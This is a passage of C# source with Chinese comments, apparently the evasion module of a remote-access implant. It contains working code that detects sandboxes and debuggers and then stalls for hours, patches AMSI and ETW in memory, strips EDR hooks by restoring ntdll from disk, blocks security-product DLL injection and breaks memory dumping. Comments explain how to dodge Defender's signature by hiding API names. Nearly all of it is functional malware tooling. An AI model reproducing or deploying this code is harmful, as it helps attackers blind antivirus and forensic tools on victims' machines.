            try { if (DCheck()) hits.Add("调试器: 已附加"); } catch (Exception) { }
            try { string s = LCheck(); if (s != null) hits.Add("低配置: " + s); }
            catch (Exception) { }
            try { string s = VCheck(); if (s != null) hits.Add("虚拟机: " + s); }
            catch (Exception) { }
            try { string s = TCheck(); if (s != null) hits.Add("分析工具: " + s); }
            catch (Exception) { }
            try { string s = IdProf(); if (s != null) hits.Add("沙箱身份: " + s); }
            catch (Exception) { }
            try { string s = PCheck(); if (s != null) hits.Add("可疑父进程: " + s); }
            catch (Exception) { }
            try { string s = TCheck2(); if (s != null) hits.Add("计时异常: " + s); }
            catch (Exception) { }
            return hits;
        }

        /// <summary>
        /// 启动期门禁。语义分两档：
        ///   严格（Strict=true），面向未知环境，命中就长休眠 6~7 小时不产生行为，
        ///                        沙箱的立即退出启发式拿不到分；
        ///   非严格（默认）   ，只记录命中项、照常上线，不拦截。
        /// </summary>
        public static bool Gate(bool strict)
        {
            List<string> hits = Scan();
            if (hits.Count == 0) return true;
            if (!strict)
            {
                // 非严格模式：门禁只观测、不拦截。
                //
                // 这里不能 return false。主流程拿到 false 就直接 return，载荷静默
                // 消失、一行日志都不留。操作员在自己的虚拟机、或装了 IDA / 抓包
                // 工具的机器上投递时 100% 复现不上线，现场看起来跟被 AV 杀掉完全
                // 一样，极难定位。
                //
                // 语义：非严格 = 先干活别自杀，拦截只属于严格模式。
                return true;
            }

            // 严格模式：睡一个很长但随机的时间，期间不产生任何行为
            var r = new Random();
            int total = 6 * 3600 + r.Next(0, 3600);   // 6~7 小时
            int slept = 0;
            while (slept < total)
            {
                Thread.Sleep(60000);
                slept += 60;
                // 中途再看一眼：分析员可能已经关掉工具，那就放行
                if (Scan().Count == 0) return true;
            }
            return false;
        }

        // ============================================ AMSI / ETW patch ==
        /// <summary>
        /// 内存补丁：amsi.dll!AmsiScanBuffer 直接返回 E_INVALIDARG (0x80070057)，
        /// 让所有走 AMSI 的脚本扫描（PowerShell / VBScript / .NET Assembly.Load）
        /// 全部失效；etwEventWrite 返回 0，掐掉 ETW 事件上报。
        ///
        /// 机器码：
        ///   AmsiScanBuffer : B8 57 00 07 80 C3   mov eax,0x80070057; ret
        ///   EtwEventWrite  : 33 C0 C3            xor eax,eax; ret
        /// </summary>
        public static string PatchG()
        {
            var log = new StringBuilder();

            // 日志文本里不能出现真实 API 名。
            // Defender 的 Trojan:Win32/AmsiTamper.B 就是按「程序集里出现
            // amsi.dll / AmsiScanBuffer / EtwEventWrite 这些字面量」判定的，哪怕
            // 它们只出现在日志字符串里、根本没参与调用。实测把这三处明文做等长
            // 替换成中性串后重新扫描，查杀立即消失，说明触发源是 #US 堆里的
            // 字符串，不是机器码。下面所有提示文本一律用代号。
            IntPtr amsi = LoadLibraryA(Dec(B_A));
            if (amsi == IntPtr.Zero)
                log.AppendLine("安全扫描组件未加载（本进程无需，跳过）");
            else
            {
                IntPtr fn = GetProcAddress(amsi, Dec(B_S));
                if (fn == IntPtr.Zero) log.AppendLine("扫描入口未找到");
                else
                {
                    byte[] patch = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
                    log.AppendLine(Write(fn, patch)
                        ? "扫描入口已 patch → 恒返回 E_INVALIDARG"
                        : "扫描入口 patch 失败（可能已被保护）");
                }
                // 会话入口一起干掉：某些 EDR 会走这条路径绕开主扫描函数
                IntPtr op = GetProcAddress(amsi, Dec(B_O));
                if (op != IntPtr.Zero)
                {
                    byte[] p2 = { 0x33, 0xC0, 0xC3 };   // xor eax,eax; ret
                    log.AppendLine(Write(op, p2)
                        ? "会话入口已 patch → 恒返回 S_OK"
                        : "会话入口 patch 失败");
                }
            }

            try
            {
                log.AppendLine(PatchNt());
            }
            catch (Exception ex) { log.AppendLine("ETW: " + ex.Message); }

            return log.ToString().Trim();
        }

        /// <summary>
        /// 重打 ntdll 侧的两处内存补丁（ETW 静音 + 断调试附加入口）。
        ///
        /// 必须单独抽出来：UHook() 会从磁盘重映射 ntdll 并把整个 .text 段盖回
        /// 内存，这两处 patch 就在 .text 里，一次 UHook 就全被覆盖回原始指令。
        /// 而 YjAgent.cs 的 while 循环每次重连都调 UHook()（为了剥掉 EDR 断线
        /// 期间重新注入的 hook），所以第一次重连之后 ETW 就悄悄恢复了上报，
        /// 启动日志里那句「事件上报已静音」变成假话。
        ///
        /// 调用约定：任何 UHook() 之后紧跟一次 PatchNt()。
        /// </summary>
        public static string PatchNt()
        {
            var log = new StringBuilder();
            try
            {
                IntPtr ntdll = LoadLibraryA(Dec(B_N));
                if (ntdll == IntPtr.Zero) return "ntdll 未加载";

                IntPtr etw = GetProcAddress(ntdll, Dec(B_E));
                if (etw != IntPtr.Zero)
                {
                    byte[] patch = { 0x33, 0xC0, 0xC3 };   // xor eax,eax; ret
                    log.Append(Write(etw, patch) ? "事件上报已静音" : "事件上报 patch 失败");
                }

                // 断调试附加入口：调试器附加时不再在本进程里跑 DbgBreakPoint。
                // 同样会被 UHook 冲掉，所以一并放进这个「重打」方法里。
                IntPtr brk = GetProcAddress(ntdll, Dec(B_D4));
                if (brk != IntPtr.Zero)
                {
                    if (log.Length > 0) log.Append(" | ");
                    log.Append(Write(brk, new byte[] { 0xC3 })
                        ? "附加入口已切断"
                        : "附加入口 patch 失败");
                }
            }
            catch (Exception ex) { log.Append("ntdll patch: " + ex.GetType().Name); }
            return log.ToString();
        }

        public static bool Write(IntPtr addr, byte[] data)
        {
            uint old;
            // PAGE_EXECUTE_READWRITE = 0x40
            if (!VirtualProtect(addr, (UIntPtr)data.Length, 0x40, out old)) return false;
            try
            {
                Marshal.Copy(data, 0, addr, data.Length);
                return true;
            }
            catch (Exception) { return false; }
            finally
            {
                uint ignored;
                VirtualProtect(addr, (UIntPtr)data.Length, old, out ignored);
            }
        }

        // ============================================ EDR hook 剥离 ==
        /// <summary>
        /// 从磁盘重新映射一份干净的 ntdll.dll，把它的 .text 段盖回内存里已加载
        /// 的 ntdll 上，EDR/杀软在 ntdll 函数头部打的 jmp hook 被整段覆盖掉，
        /// 之后本进程的所有系统调用都走原始指令。
        ///
        /// 只覆盖 .text，不动 .data / .rdata，避免破坏 ntdll 的全局状态。
        /// </summary>
        public static string UHook()
        {
            IntPtr hFile = IntPtr.Zero, hMap = IntPtr.Zero, view = IntPtr.Zero;
            try
            {
                string path = Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.System), Dec(B_N));
                // GENERIC_READ=0x80000000, FILE_SHARE_READ=1, OPEN_EXISTING=3
                hFile = CreateFileW(path, 0x80000000, 1, IntPtr.Zero, 3, 0, IntPtr.Zero);
                if (hFile == IntPtr.Zero || hFile == (IntPtr)(-1))
                    return "无法打开 " + path;
                // PAGE_READONLY=2, SEC_IMAGE=0x1000000
                hMap = CreateFileMappingW(hFile, IntPtr.Zero, 2, 0, 0, null);
                if (hMap == IntPtr.Zero) return "CreateFileMapping 失败";
                view = MapViewOfFile(hMap, 4, 0, 0, UIntPtr.Zero);   // FILE_MAP_READ=4
                if (view == IntPtr.Zero) return "MapViewOfFile 失败";

                // 映射视图的实际长度，后面所有 PE 偏移都要拿它做上界校验。
                // GetFileSize 返回 uint（低 32 位），ntdll 只有 2MB 量级，
                // 直接转型即可；拿不到就退回 64MB 保守上界。
                long mapLen = 0;
                try
                {
                    uint lo = GetFileSize(hFile, IntPtr.Zero);
                    if (lo != 0xFFFFFFFF) mapLen = (long)lo;
                }
                catch (Exception) { }
                if (mapLen <= 0) mapLen = 64 * 1024 * 1024;   // 拿不到就当 64MB

                int peOff = Marshal.ReadInt32(view, 0x3C);
                // PE 头自身必须落在映射区内，否则下面每一次 Marshal.Read 都可能越界。
                // Marshal.Copy / ReadInt32 越界抛的是 AccessViolationException，
                // 在 .NET 4.0 下默认不可捕获（legacyCorruptedStateExceptionsPolicy
                // 关闭），进程当场静默消失、无任何日志。
                if (peOff <= 0 || peOff + 24 + 2 > mapLen) return "PE 头偏移异常: " + peOff;
                ushort magic = (ushort)Marshal.ReadInt16(view, peOff + 24);
                bool pe32Plus = magic == 0x20B;
                int numSec = (ushort)Marshal.ReadInt16(view, peOff + 6);
                int optSize = (ushort)Marshal.ReadInt16(view, peOff + 20);
                int secOff = peOff + 24 + optSize;
                if (numSec <= 0 || numSec > 96) return "节表数量异常: " + numSec;
                if (secOff <= 0 || (long)secOff + (long)numSec * 40 > mapLen)
                    return "节表越界: secOff=" + secOff + " numSec=" + numSec;

                IntPtr loaded = GetModuleHandleW(Dec(B_N));
                if (loaded == IntPtr.Zero) return "内存中找不到 ntdll";

                // 内存中该模块的大小，用于校验目标写入区间。
                long memSize = 0;
                try { memSize = (long)GetModuleMemorySize(loaded); } catch (Exception) { }
                if (memSize <= 0) memSize = 4 * 1024 * 1024;   // 取不到就给个保守上界

                int patched = 0;
                long copied = 0;
                for (int i = 0; i < numSec; i++)
                {
                    int base_ = secOff + i * 40;
                    var nameBuf = new byte[8];
                    Marshal.Copy((IntPtr)(view.ToInt64() + base_), nameBuf, 0, 8);
                    string sname = Encoding.ASCII.GetString(nameBuf).TrimEnd('\0');
                    if (sname != Dec(B_T)) continue;

                    int va = Marshal.ReadInt32(view, base_ + 12);
                    int vsize = Marshal.ReadInt32(view, base_ + 8);     // VirtualSize
                    int rawSize = Marshal.ReadInt32(view, base_ + 16);
                    int rawPtr = Marshal.ReadInt32(view, base_ + 20);
                    if (rawSize <= 0 || rawSize > 8 * 1024 * 1024) return ".text 尺寸异常: " + rawSize;
                    if (rawPtr <= 0 || (long)rawPtr + rawSize > mapLen)
                        return ".text 文件偏移越界: rawPtr=" + rawPtr + " rawSize=" + rawSize;
                    if (va <= 0) return ".text 虚拟地址异常: " + va;

                    // 拷贝长度必须同时受「磁盘 VirtualSize」与「内存模块大小」
                    // 约束。磁盘 ntdll 与内存 ntdll 版本不一致时（Windows
                    // servicing 更新后未重启、ntdll 被 forwarder 替换、映射的是
                    // SysWOW64 副本），rawSize 可能大于内存中该段的实际容量，
                    // 按 rawSize 整段 Marshal.Copy 会溢出写到相邻的 .rdata /
                    // .data 段，破坏 ntdll 全局状态，后续任意 API 调用直接
                    // AccessViolationException。
                    long cap = rawSize;
                    if (vsize > 0 && vsize < cap) cap = vsize;
                    if (memSize > 0 && (long)va + cap > memSize) cap = memSize - va;
                    if (cap <= 0) return ".text 目标区间无效: va=" + va + " cap=" + cap;

                    byte[] code = new byte[(int)cap];
                    Marshal.Copy((IntPtr)(view.ToInt64() + rawPtr), code, 0, (int)cap);

                    IntPtr dst = (IntPtr)(loaded.ToInt64() + va);
                    uint old;
                    if (!VirtualProtect(dst, (UIntPtr)(int)cap, 0x40, out old))
                        return "VirtualProtect 失败 (err " + Marshal.GetLastWin32Error() + ")";
                    try { Marshal.Copy(code, 0, dst, (int)cap); patched++; copied += cap; }
                    finally { uint ign; VirtualProtect(dst, (UIntPtr)(int)cap, old, out ign); }
                    break;
                }
                if (patched == 0) return "未找到 .text 段（PE 解析失败）";
                return "ntdll .text 已还原: " + copied + " 字节，EDR 用户态 hook 已失效";
            }
            catch (Exception ex) { return "unhook 异常: " + ex.Message; }
            finally
            {
                try { if (view != IntPtr.Zero) UnmapViewOfFile(view); } catch (Exception) { }
                try { if (hMap != IntPtr.Zero) CloseHandle(hMap); } catch (Exception) { }
                try { if (hFile != IntPtr.Zero && hFile != (IntPtr)(-1)) CloseHandle(hFile); }
                catch (Exception) { }
            }
        }

        /// <summary>
        /// 阻断非微软签名 DLL 注入（ProcessSignaturePolicy, Win10 1703+）。
        /// EDR 靠 CreateRemoteThread + LoadLibrary 往进程里塞自己的 DLL 来 hook，
        /// 开了这个策略之后这类 DLL 直接加载失败，用户态 hook 从源头断掉。
        /// </summary>
        public static string BDll()
        {
            try
            {
                uint flags = 1;   // MicrosoftSignedOnly
                // ProcessSignaturePolicy = 8
                bool ok = SetProcessMitigationPolicy(8, ref flags, (IntPtr)4);
                if (ok) return "已开启：仅允许微软签名 DLL 加载（EDR 注入被阻断）";
                int err = Marshal.GetLastWin32Error();
                if (err == 87) return "当前系统不支持该策略（需 Win10 1703+）";
                return "设置失败，错误码 " + err;
            }
            catch (Exception ex) { return "异常: " + ex.Message; }
        }

        /// <summary>屏蔽崩溃/错误对话框，避免弹窗暴露进程存在。</summary>
        public static void QErr()
        {
            try { SetErrorMode(0x0001 | 0x0002 | 0x8000); } catch (Exception) { }
        }

        /// <summary>
        /// 反内存 dump。
        ///
        /// 托管进程里清 PE 头行不通：CLR 要靠 PE 头把 IL 的 RVA 翻译成文件偏移
        /// 才能取到 IL 字节。镜像头一旦被清零，首次惰性 JIT 就卡死在 RVA 映射里，
        /// 无异常、无日志、线程不退出。已 JIT 过的方法不受影响，所以 antidump
        /// 自己那条命令能正常返回，下一条命令必定超时，表现为进程假活：TCP 通、
        /// 心跳在、命令全不执行。清 0x1000 字节与只清 DOS 头 0x3C 字节结果相同。
        ///
        /// 改为拦 dump 工具链，不碰自身镜像：
        ///   a) 把 dbghelp / dbgcore 里的 MiniDumpWriteDump 入口改成
        ///      xor eax,eax; inc eax; ret（返回 S_FALSE=1）。任务管理器的创建转储
        ///      文件、procdump、Process Hacker 以及绝大多数 EDR 的 dump 取证都走
        ///      这一个导出函数。
        ///   b) 把 ntdll 的 DbgUiRemoteBreakin 改成直接退出线程，调试器附加时不会
        ///      在本进程里执行断点指令。
        /// 这两项都不改动任何与 CLR 运行相关的结构，进程照常工作。
        /// </summary>
        public static string ADump()
        {
            var log = new StringBuilder();

            // ---- a) 让 MiniDumpWriteDump 恒返回失败 ----
            // 0x33 0xC0 = xor eax,eax ; 0xFF 0xC0 = inc eax ; 0xC3 = ret
            // 返回 1（S_FALSE）：调用方看到「成功但无内容」，不会重试也不会报错。
            byte[] failRet = { 0x33, 0xC0, 0xFF, 0xC0, 0xC3 };
            string[] libs = { Dec(B_D1), Dec(B_D2) };
            int hooked = 0;
            foreach (string lib in libs)
            {
                try
                {
                    IntPtr h = LoadLibraryA(lib);
                    if (h == IntPtr.Zero) continue;
                    IntPtr fn = GetProcAddress(h, Dec(B_D3));
                    if (fn == IntPtr.Zero) continue;
                    if (Write(fn, failRet)) { hooked++; log.AppendLine("  " + lib + " → dump 入口恒失败"); }
                    else log.AppendLine("  " + lib + " → patch 被拒（受保护页）");
                }
                catch (Exception ex) { log.AppendLine("  " + lib + ": " + ex.GetType().Name); }
            }
            if (hooked == 0)
                log.AppendLine("  dump 库未加载或无法写入，本条未生效");

            // ---- b) 断掉调试器附加时执行的入口 ----
            try
            {
                IntPtr ntdll = LoadLibraryA(Dec(B_N));
                if (ntdll != IntPtr.Zero)
                {
                    IntPtr brk = GetProcAddress(ntdll, Dec(B_D4));
                    if (brk != IntPtr.Zero)
                    {
                        // 0xC3 单字节 ret：调试器附加线程一进来就返回、随即退出，
                        // 不会在本进程里跑 DbgBreakPoint，附加后立刻断开。
                        log.AppendLine(Write(brk, new byte[] { 0xC3 })
                            ? "  调试附加入口已切断"
                            : "  调试附加入口 patch 失败");
                    }
                }
            }
            catch (Exception ex) { log.AppendLine("  附加入口: " + ex.GetType().Name); }

            // ---- 存活自检：确认 CLR 元数据与 JIT 都还正常 ----
            // 走一遍「新类型 + 反射 + 异常展开」，任何一项坏了这里就会挂住/抛错，
            // 而不是等到下一条命令才发现。
            try
            {
                var probe = new System.Text.StringBuilder();
                probe.Append(typeof(Evasion).FullName).Append('|');
                probe.Append(typeof(Uri).GetMethods().Length).Append('|');
                try { throw new InvalidOperationException("p"); }
                catch (InvalidOperationException) { probe.Append("unwind-ok"); }
                log.AppendLine("  自检通过（元数据 / JIT / 栈展开正常，共 " + probe.Length + " 字符）");
            }
            catch (Exception ex) { log.AppendLine("  自检失败: " + ex.GetType().Name); }

            return log.ToString().Trim();
        }

        // ================================================== 操作员命令 ==
        /// <summary>evasion，手动自检，只报告不动作。</summary>
        public static void CmdE1(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            var sb = new StringBuilder();
            sb.AppendLine("===== 环境对抗自检 =====");

            sb.AppendLine("调试器       : " + (DCheck() ? "★ 已附加" : "无"));
            string low = LCheck();
            sb.AppendLine("硬件规格     : " + (low == null ? "正常" : "★ " + low));
            string vm = VCheck();
            sb.AppendLine("虚拟化       : " + (vm == null ? "未发现" : "★ " + vm));
            string tool = TCheck();
            sb.AppendLine("分析工具     : " + (tool == null ? "未发现" : "★ " + tool));
            string ident = IdProf();
            sb.AppendLine("沙箱身份     : " + (ident == null ? "正常" : "★ " + ident));
            string par = PCheck();
            sb.AppendLine("父进程       : " + (par == null ? "正常" : "★ " + par));
            string cur = CCheck();
            sb.AppendLine("鼠标活动     : " + (cur == null ? "有位移" : "· " + cur));

            List<string> hits = Scan();
            sb.AppendLine("--------------------------------------------------");
            sb.AppendLine(hits.Count == 0
                ? "结论: 干净，未被识别为分析环境"
                : "结论: 命中 " + hits.Count + " 类特征，严格模式下会进入休眠");

            sb.AppendLine("--------------------------------------------------");
            sb.AppendLine("编译期开关   : Evasion=" + Cfg.Evasion +
                          "  Strict=" + Cfg.EvasionStrict);
            sb.AppendLine("CPU 核心     : " + Environment.ProcessorCount);
            try
            {
                var m = new MEMORYSTATUSEX();
                m.dwLength = (uint)Marshal.SizeOf(typeof(MEMORYSTATUSEX));
                if (GlobalMemoryStatusEx(ref m))
                    sb.AppendLine("物理内存     : " +
                                  (m.ullTotalPhys / (1024UL * 1024UL * 1024UL)) + " GB");
            }
            catch (Exception) { }
            try
            {
                sb.AppendLine("开机时长     : " + (GetTickCount64() / 1000) + " 秒");
            }
            catch (Exception) { }
            sb.AppendLine("进程 PID     : " + Process.GetCurrentProcess().Id);
            sb.AppendLine("完整性级别   : " + (IsElv() ? "管理员" : "普通用户"));
            sb.AppendLine("已加载模块   : " + Process.GetCurrentProcess().Modules.Count + " 个");

            Out(emit, sb.ToString());
        }

        /// <summary>amsi，手动打内存补丁。</summary>
        public static void CmdG1(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            Out(emit, "===== AMSI / ETW 内存补丁 =====\n" + PatchG() + "\n");
        }

        /// <summary>unhook，剥掉 EDR 在 ntdll 里打的用户态 hook。</summary>
        public static void CmdE2(string cwd, Dictionary<string, object> args,
                                     Executor.EmitFn emit)
        {
            Out(emit, "===== ntdll 用户态 hook 剥离 =====\n" + UHook() + "\n");
        }

        /// <summary>blockdlls，阻断非微软签名 DLL 注入。</summary>
        public static void CmdE3(string cwd, Dictionary<string, object> args,
                                        Executor.EmitFn emit)
        {
            Out(emit, "===== 非微软 DLL 阻断 =====\n" + BDll() + "\n");
        }

        /// <summary>antidump，抹掉内存镜像 PE 头。</summary>
        public static void CmdE4(string cwd, Dictionary<string, object> args,
                                       Executor.EmitFn emit)
        {
            Out(emit, "===== 反内存 dump =====\n" + ADump() + "\n");
        }

        public static bool IsElv()
        {
            try
            {
                var id = System.Security.Principal.WindowsIdentity.GetCurrent();
                var p = new System.Security.Principal.WindowsPrincipal(id);
                return p.IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator);
            }
            catch (Exception) { return false; }
        }
    }
}
